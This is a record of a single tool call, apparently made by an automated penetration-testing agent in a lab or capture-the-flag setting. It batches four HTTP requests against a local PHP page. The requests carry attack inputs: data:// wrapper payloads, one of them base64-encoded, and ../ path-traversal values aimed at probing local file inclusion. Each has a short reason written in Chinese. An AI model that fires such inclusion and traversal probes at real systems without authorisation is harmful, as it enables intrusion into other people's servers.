# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"data_wrapper_plain","params":{"max-body-size":300,"packet":"GET /post.php?id=data://text/plain,HELLO123X HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"检测含 :// 时是否绕过目录前缀直接 include","tool_name":"do_http_request"},{"identifier":"data_wrapper_b64","params":{"max-body-size":300,"packet":"GET /post.php?id=data://text/plain;base64,SEVMTE8xMjM= HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"data 包装器 base64 变体","tool_name":"do_http_request"},{"identifier":"parent_static_binary","params":{"max-body-size":300,"packet":"GET /post.php?id=../static/images/script_kiddie.jpg HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"二进制文件包含测试：判断 .. 是否真的不可用","tool_name":"do_http_request"},{"identifier":"parent_post_self","params":{"max-body-size":300,"packet":"GET /post.php?id=../post.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","timeout":15},"reason":"自包含递归测试","tool_name":"do_http_request"}],"identifier":"wrapper_and_binary_tests"}
```

